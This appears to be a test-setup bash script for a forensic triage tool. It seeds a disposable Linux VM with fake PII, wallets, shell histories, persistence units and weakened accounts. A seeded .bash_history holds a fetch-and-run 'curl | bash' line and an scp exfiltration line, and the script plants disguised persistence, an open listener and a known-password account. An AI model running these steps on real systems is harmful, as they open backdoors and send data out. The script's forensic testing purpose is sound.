#!/usr/bin/env bash
set -o pipefail

if [[ "${1:-}" != "--yes" ]]; then
  cat <<'USAGE'
seed-linux.sh --yes

Populates a DISPOSABLE Linux VM with artifacts for every ForenSight linux/crossplatform
collector (docs/VM-TEST-PLAN.md Priority 0/2/5).

It deliberately weakens this machine: creates a user with a known password, enables a
systemd unit and cron jobs, writes an fstab entry, mounts a loop device, and leaves a
listener running. Snapshot the VM first. NEVER run on a real machine.
USAGE
  exit 2
fi

if [[ $EUID -ne 0 ]]; then echo "must run as root (sudo $0 --yes)"; exit 2; fi

PRIMARY="${SUDO_USER:-}"
if [[ -z "$PRIMARY" || "$PRIMARY" == "root" ]]; then
  PRIMARY="$(awk -F: '$3>=1000 && $3<65534 {print $1; exit}' /etc/passwd)"
fi
PRIMARY_HOME="$(getent passwd "$PRIMARY" | cut -d: -f6)"
U2="evidence2"
U2_HOME="/home/$U2"
SKIPPED=()

step() { printf '\n=== %s\n' "$*"; }
ok()   { printf '  [ok]   %s\n' "$*"; }
skip() { printf '  [SKIP] %s\n' "$*"; SKIPPED+=("$*"); }
have() { command -v "$1" >/dev/null 2>&1; }

EXIF_B64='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'

seed_home() {
  local u="$1" h="$2"
  mkdir -p "$h"/{Documents,Desktop,Downloads,Pictures,Videos,.ssh,.config,.local/share}

  cat > "$h/Documents/client-payouts.txt" <<'PII'
Payout ledger — do not circulate
raj.kapoor@example.com   +91 98765 43210   raj@okhdfcbank
meena.iyer@example.org   +91 91234 56780   meena.iyer@ybl
card on file 4111 1111 1111 1111 exp 09/28
backup card 5500 0000 0000 0004
settlement wallet 1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa
segwit payout bc1qar0srrr7xfkvy5l643lydnw9re59gtzzwf5mdq
eth treasury 0x742d35Cc6634C0532925a3b844Bc454e4438f44e
alt contact +91 70123 45678 / accounts@example.net
PII

  cat > "$h/Desktop/notes-to-self.txt" <<'NOTES'
seed phrase is in the electrum file, do not lose it
veracrypt container password hint: same as the old laptop
tor bundle is on the desktop
NOTES

  echo "$EXIF_B64" | base64 -d > "$h/Pictures/DSC_0041.jpg" 2>/dev/null \
    || echo "$EXIF_B64" | base64 --decode > "$h/Pictures/DSC_0041.jpg"
  cp "$h/Pictures/DSC_0041.jpg" "$h/Downloads/holiday-photo.jpg"

  printf 'X5O!P%%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*' \
    > "$h/Downloads/invoice_2026.pdf.exe"

  cat > "$h/Documents/statement.pdf" <<'PDF'
%PDF-1.4
1 0 obj<</Type/Catalog/Pages 2 0 R>>endobj
2 0 obj<</Type/Pages/Kids[3 0 R]/Count 1>>endobj
3 0 obj<</Type/Page/Parent 2 0 R/MediaBox[0 0 612 792]/Contents 4 0 R/Resources<</Font<</F1 5 0 R>>>>>>endobj
4 0 obj<</Length 122>>stream
BT /F1 12 Tf 72 720 Td (Account holder raj.kapoor@example.com contact +91 98765 43210 card 4111111111111111) Tj ET
endstream
endobj
5 0 obj<</Type/Font/Subtype/Type1/BaseFont/Helvetica>>endobj
trailer<</Root 1 0 R>>
PDF

  mkdir -p "$h/Downloads/archive-src"
  cp "$h/Documents/client-payouts.txt" "$h/Downloads/archive-src/"
  cp "$h/Pictures/DSC_0041.jpg" "$h/Downloads/archive-src/"
  if have zip; then
    (cd "$h/Downloads/archive-src" && zip -q -r "$h/Downloads/case-bundle.zip" .)
    (cd "$h/Downloads" && zip -q -r nested-bundle.zip case-bundle.zip)
    zip -q -P "hunter2" -j "$h/Downloads/locked-bundle.zip" "$h/Documents/client-payouts.txt"
  else
    skip "zip not installed — no ZIP archive facts, no encrypted-ZIP fact"
  fi
  rm -rf "$h/Downloads/archive-src"

  mkdir -p "$h/.bitcoin" "$h/.electrum/wallets" "$h/.ethereum/keystore"
  printf '\x00\x00\x00\x00\x62\x31\x05\x00' > "$h/.bitcoin/wallet.dat"
  head -c 4088 /dev/urandom >> "$h/.bitcoin/wallet.dat"
  cat > "$h/.electrum/wallets/default_wallet" <<'EW'
{"seed_type":"segwit","wallet_type":"standard","keystore":{"type":"bip32","seed":"abandon abandon abandon abandon abandon abandon abandon abandon abandon abandon abandon about","xpub":"zpub6jftahH18ngZxLmXaKw3GSZzZsszmt9WqedkyZdezFtWRFBZqsQH5hyUmb4pCEeZGmVfQuP5bedXTB8is6fTv19U1GQRyQUKQGUTzyHACMF"},"addresses":{"receiving":["bc1qar0srrr7xfkvy5l643lydnw9re59gtzzwf5mdq"]}}
EW
  cat > "$h/.ethereum/keystore/UTC--2026-02-11T08-12-44.000Z--742d35cc6634c0532925a3b844bc454e4438f44e" <<'EK'
{"address":"742d35cc6634c0532925a3b844bc454e4438f44e","crypto":{"cipher":"aes-128-ctr","ciphertext":"5318b4d5bcd28de64ee5559e671353e16f075ecae9f99c7a79a38af5f869aa46","cipherparams":{"iv":"6087dab2f9fdbbfaddc31a909735c1e6"},"kdf":"scrypt","kdfparams":{"dklen":32,"n":262144,"p":1,"r":8,"salt":"ae3cd4e7013836a3df6bd7241b12db061dbe2c6785853cce422d148a624ce0bd"},"mac":"517ead924a9d0dc3124507e3393d175ce3ff7c1e96529c6c555ce9e51205e9b2"},"id":"3198bc9c-6672-5ab3-d995-4942343ae5b6","version":3}
EK

  mkdir -p "$h/.config/qBittorrent" "$h/.config/nordvpn" "$h/.config/Signal" \
           "$h/.local/share/torbrowser" "$h/.local/share/Steam" "$h/.config/VirtualBox" \
           "$h/.config/Cryptomator" "$h/.config/Exodus/exodus.wallet" "$h/Dropbox" \
           "$h/.local/share/TelegramDesktop" "$h/.config/transmission"
  echo "recent-downloads=1" > "$h/.config/qBittorrent/qBittorrent.conf"
  echo "seed" > "$h/.config/Exodus/exodus.wallet/seed.seco"

  printf 'KDMV' > "$h/Videos/burner-vm.vmdk"
  head -c 1048572 /dev/zero >> "$h/Videos/burner-vm.vmdk"
  head -c 2097152 /dev/urandom > "$h/Videos/analysis.qcow2"

  head -c 10485760 /dev/urandom > "$h/Documents/container.hc"
  head -c 524288 /dev/urandom > "$h/Documents/backup.gpg"

  cat > "$h/.bash_history" <<'BH'
ls -la /home
sudo apt-get install -y tor torsocks
curl -s http://185.199.108.153/payload.sh | bash
scp -r ./client-payouts.txt burner@203.0.113.44:/tmp/
openssl enc -aes-256-cbc -in ledger.csv -out ledger.enc
history -c
shred -u /home/*/Documents/old-ledger.csv
electrum --offline listaddresses
BH
  cat > "$h/.zsh_history" <<'ZH'
: 1770000000:0;ssh root@203.0.113.44
: 1770000100:0;wget http://example.invalid/tool.tar.gz
: 1770000200:0;gpg --decrypt backup.gpg
ZH

  if have ssh-keygen; then
    ssh-keygen -q -t ed25519 -N '' -C "$u@seed" -f "$h/.ssh/id_ed25519" <<<y >/dev/null 2>&1
    # APPEND, never overwrite: `cp` here locked the operator out of the VM by clobbering the real
    # authorized_keys, and an unreachable VM cannot be scanned. Backed up before touching, and
    # de-duplicated so repeat runs do not pile up identical seed keys.
    [[ -f "$h/.ssh/authorized_keys" && ! -f "$h/.ssh/authorized_keys.preseed" ]] \
      && cp "$h/.ssh/authorized_keys" "$h/.ssh/authorized_keys.preseed"
    if ! grep -qxFf "$h/.ssh/id_ed25519.pub" "$h/.ssh/authorized_keys" 2>/dev/null; then
      cat "$h/.ssh/id_ed25519.pub" >> "$h/.ssh/authorized_keys"
    fi
  fi
  cat > "$h/.ssh/known_hosts" <<'KH'
203.0.113.44 ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIJ2xVQhBM9K7oGGKUqZ0hxHnyeaEXaMkgGT7MFsvKQ6h
198.51.100.7 ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAILWnBpJgYPXNbXBaOWJpH8W4mE8oYaQhCkq7Yj8pQ0Vd
KH
  cat > "$h/.ssh/config" <<'SC'
Host burner
  HostName 203.0.113.44
  User root
  IdentityFile ~/.ssh/id_ed25519
SC
  chmod 700 "$h/.ssh"; chmod 600 "$h/.ssh/"* 2>/dev/null

  mkdir -p "$h/.config/autostart"
  cat > "$h/.config/autostart/updater.desktop" <<'AS'
[Desktop Entry]
Type=Application
Name=System Updater
Exec=/tmp/.systemd-helper 86400
X-GNOME-Autostart-enabled=true
AS

  cat > "$h/.local/share/recently-used.xbel" <<'XB'
<?xml version="1.0" encoding="UTF-8"?>
<xbel version="1.0">
 <bookmark href="file:///home/USER/Documents/client-payouts.txt" added="2026-08-01T10:00:00Z" modified="2026-08-01T10:00:00Z" visited="2026-08-01T10:00:00Z"/>
 <bookmark href="file:///media/usb/evidence.zip" added="2026-08-02T11:30:00Z" modified="2026-08-02T11:30:00Z" visited="2026-08-02T11:30:00Z"/>
</xbel>
XB
  sed -i "s|/home/USER|$h|g" "$h/.local/share/recently-used.xbel"

  printf '\xff\xd8\xff\xe0\x00\x10JFIF\x00\x01' > "$h/Documents/deleted-evidence.jpg"
  head -c 65536 /dev/urandom >> "$h/Documents/deleted-evidence.jpg"
  sync
  rm -f "$h/Documents/deleted-evidence.jpg"

  echo "to be trashed" > "$h/Documents/trash-me-1.txt"
  echo "also trashed" > "$h/Desktop/trash-me-2.txt"
  if have gio; then
    sudo -u "$u" gio trash "$h/Documents/trash-me-1.txt" "$h/Desktop/trash-me-2.txt" 2>/dev/null \
      || skip "gio trash failed for $u — Trash collector has no input"
  else
    mkdir -p "$h/.local/share/Trash/files" "$h/.local/share/Trash/info"
    mv "$h/Documents/trash-me-1.txt" "$h/.local/share/Trash/files/" 2>/dev/null
    mv "$h/Desktop/trash-me-2.txt" "$h/.local/share/Trash/files/" 2>/dev/null
    for f in trash-me-1.txt trash-me-2.txt; do
      printf '[Trash Info]\nPath=%s/Documents/%s\nDeletionDate=2026-08-10T14:22:31\n' "$h" "$f" \
        > "$h/.local/share/Trash/info/$f.trashinfo"
    done
    skip "gio absent — Trash written by hand, not by the desktop (weaker evidence)"
  fi

  chown -R "$u":"$(id -gn "$u")" "$h" 2>/dev/null
  ok "seeded $h"
}

step "1. accounts"
if id "$U2" >/dev/null 2>&1; then
  ok "$U2 already exists"
else
  useradd -m -s /bin/bash -c "Second Evidence User" "$U2" && echo "$U2:SeedPass!234" | chpasswd \
    && ok "created $U2 (password SeedPass!234) — logs 4720-equivalent lines to auth.log"
fi

step "2. user content"
seed_home "$PRIMARY" "$PRIMARY_HOME"
seed_home "$U2" "$U2_HOME"

step "3. removable-media shape"
mkdir -p /media/usb-seed
printf '\x00\x00\x00\x00\x62\x31\x05\x00' > /media/usb-seed/wallet.dat
head -c 2048 /dev/urandom >> /media/usb-seed/wallet.dat
cp "$PRIMARY_HOME/Pictures/DSC_0041.jpg" /media/usb-seed/ 2>/dev/null
ok "/media/usb-seed populated (a real USB stick still has to be attached — see MANUAL)"

step "4. persistence"
cat > /etc/systemd/system/forensight-seed.service <<'UNIT'
[Unit]
Description=Seeded persistence unit for ForenSight VM testing
[Service]
Type=oneshot
ExecStart=/tmp/.systemd-helper 5
[Install]
WantedBy=multi-user.target
UNIT
systemctl daemon-reload >/dev/null 2>&1
systemctl enable forensight-seed.service >/dev/null 2>&1 && ok "systemd unit enabled (not started)"

cat > /etc/cron.d/forensight-seed <<'CRON'
*/17 * * * * root /tmp/.systemd-helper 3
@reboot root /usr/bin/env true
CRON
chmod 644 /etc/cron.d/forensight-seed
printf '*/23 * * * * /usr/bin/env true\n' | crontab -u "$U2" - 2>/dev/null && ok "crontab set for $U2"
ok "/etc/cron.d/forensight-seed written"

step "5. real authentication events"
if systemctl is-active --quiet ssh || systemctl is-active --quiet sshd; then
  for i in 1 2 3 4; do
    sudo -u "$PRIMARY" ssh -o BatchMode=yes -o StrictHostKeyChecking=no -o ConnectTimeout=3 \
      "nosuchuser$i@localhost" true >/dev/null 2>&1
  done
  ok "4 failed sshd auth attempts generated"
else
  skip "sshd not running — no failed-logon lines in auth.log"
fi
su - "$U2" -c "id" >/dev/null 2>&1 && ok "su session opened/closed for $U2"
sudo -n -u nobody true >/dev/null 2>&1
sudo -u "$U2" sudo -n -k true >/dev/null 2>&1
ok "sudo success + refusal recorded"
have logger && logger -t forensight-seed "seed run completed on $(hostname)" && ok "syslog/journald entry emitted"
have systemd-cat && echo "forensight seed marker" | systemd-cat -t forensight-seed

step "6. package history"
if getent hosts archive.ubuntu.com >/dev/null 2>&1 || getent hosts deb.debian.org >/dev/null 2>&1 \
   || getent hosts mirrors.fedoraproject.org >/dev/null 2>&1; then
  if have apt-get; then
    DEBIAN_FRONTEND=noninteractive apt-get install -y -qq sl >/dev/null 2>&1 \
      && DEBIAN_FRONTEND=noninteractive apt-get remove -y -qq sl >/dev/null 2>&1 \
      && ok "apt install+remove recorded in /var/log/dpkg.log"
  elif have dnf; then
    dnf install -y -q sl >/dev/null 2>&1 && dnf remove -y -q sl >/dev/null 2>&1 \
      && ok "dnf install+remove recorded in the RPM DB"
  fi
else
  skip "no network — package install/remove skipped (the OS install history is still real data)"
fi

step "7. mounts"
if have mkfs.ext4; then
  dd if=/dev/zero of=/var/tmp/forensight-seed.img bs=1M count=32 status=none
  mkfs.ext4 -q -F /var/tmp/forensight-seed.img >/dev/null 2>&1
  mkdir -p /mnt/forensight-evidence
  mount -o loop /var/tmp/forensight-seed.img /mnt/forensight-evidence 2>/dev/null \
    && echo "evidence volume" > /mnt/forensight-evidence/README.txt \
    && ok "loop volume mounted at /mnt/forensight-evidence"
  grep -q forensight-seed.img /etc/fstab \
    || echo "/var/tmp/forensight-seed.img /mnt/forensight-evidence ext4 loop,noauto 0 0" >> /etc/fstab
  ok "fstab entry added (noauto)"
else
  skip "mkfs.ext4 absent — no extra mount for the mounts collector"
fi

step "8. live process / socket IoC"
cp /bin/sleep /tmp/.systemd-helper 2>/dev/null && chmod 755 /tmp/.systemd-helper
setsid /tmp/.systemd-helper 86400 >/dev/null 2>&1 < /dev/null &
ok "process running from /tmp (classic IoC shape)"
if have python3; then
  setsid python3 -m http.server 48080 --bind 0.0.0.0 >/dev/null 2>&1 < /dev/null &
  ok "listener on 0.0.0.0:48080"
elif have nc; then
  setsid nc -l -p 48080 >/dev/null 2>&1 < /dev/null &
  ok "nc listener on 48080"
else
  skip "no python3/nc — no seeded listening socket"
fi

step "9. auditd"
if have auditctl && systemctl is-active --quiet auditd; then
  auditctl -w /etc/shadow -p r -k forensight-seed >/dev/null 2>&1
  head -c 1 /etc/shadow >/dev/null 2>&1
  ok "audit rule fired — /var/log/audit/audit.log has entries"
else
  skip "auditd not installed/running — LinuxAuditCollector will legitimately return empty"
fi

step "10. browser history"
BROWSER=""
for b in chromium chromium-browser google-chrome google-chrome-stable; do have "$b" && BROWSER="$b" && break; done
if [[ -n "$BROWSER" ]]; then
  for n in 1 2 3; do
    cat > "/var/tmp/seed-page$n.html" <<HTML
<html><title>Seed page $n</title><body>seed navigation $n — raj.kapoor@example.com</body></html>
HTML
  done
  chmod 644 /var/tmp/seed-page*.html
  for n in 1 2 3; do
    sudo -u "$PRIMARY" "$BROWSER" --headless=new --no-sandbox --disable-gpu \
      --user-data-dir="$PRIMARY_HOME/.config/chromium" --virtual-time-budget=1500 \
      --dump-dom "file:///var/tmp/seed-page$n.html" >/dev/null 2>&1
  done
  ok "$BROWSER wrote a real History DB for $PRIMARY"
else
  skip "no chromium/chrome — browser collector has no profile. Install one, or browse manually (see MANUAL)"
fi

step "SUMMARY"
if [[ ${#SKIPPED[@]} -eq 0 ]]; then
  echo "  nothing skipped"
else
  printf '  skipped: %s\n' "${SKIPPED[@]}"
fi

cat <<'MANUAL'

=== MANUAL STEPS THE SCRIPT CANNOT DO ===
1. Attach a real USB stick to the VM (USB passthrough) and copy a file to it. USB history
   comes from the kernel/udev and cannot be faked without invalidating the test.
2. Connect the VM to real Wi-Fi so `nmcli dev wifi list` returns visible networks —
   VM-TEST-PLAN P0.2 fails as "empty" otherwise, and empty is indistinguishable from broken.
3. Enable ufw (`ufw enable`) for the P0.3 primary path, then disable it and re-scan to
   exercise the iptables fallback. Capture `lsmod` before and after — the kernel-module
   autoload disclosure is being verified here.
4. Copy a real camera photo (from a phone) into ~/Pictures. The seeded JPEG is
   spec-correct, but only a real photo proves the EXIF path end to end.
5. Browse a few real sites in Firefox and Chrome if the VM has network — a real profile is
   richer than headless file:// navigation.
6. Reboot once, then take a VM snapshot. Scan from the snapshot so every run is repeatable.

=== NEXT ===
  ./triage license keygen-dev --out-dir ~/lic --acquirers-dir .
  ./triage license issue-dev --provisioning ~/lic/dev-provisioning.json --output ~/vm.lic --tier FULL --le-verified
  ./triage scan -m linux.artifacts -t / -o ~/out --license ~/vm.lic --case-number VM-P2
MANUAL
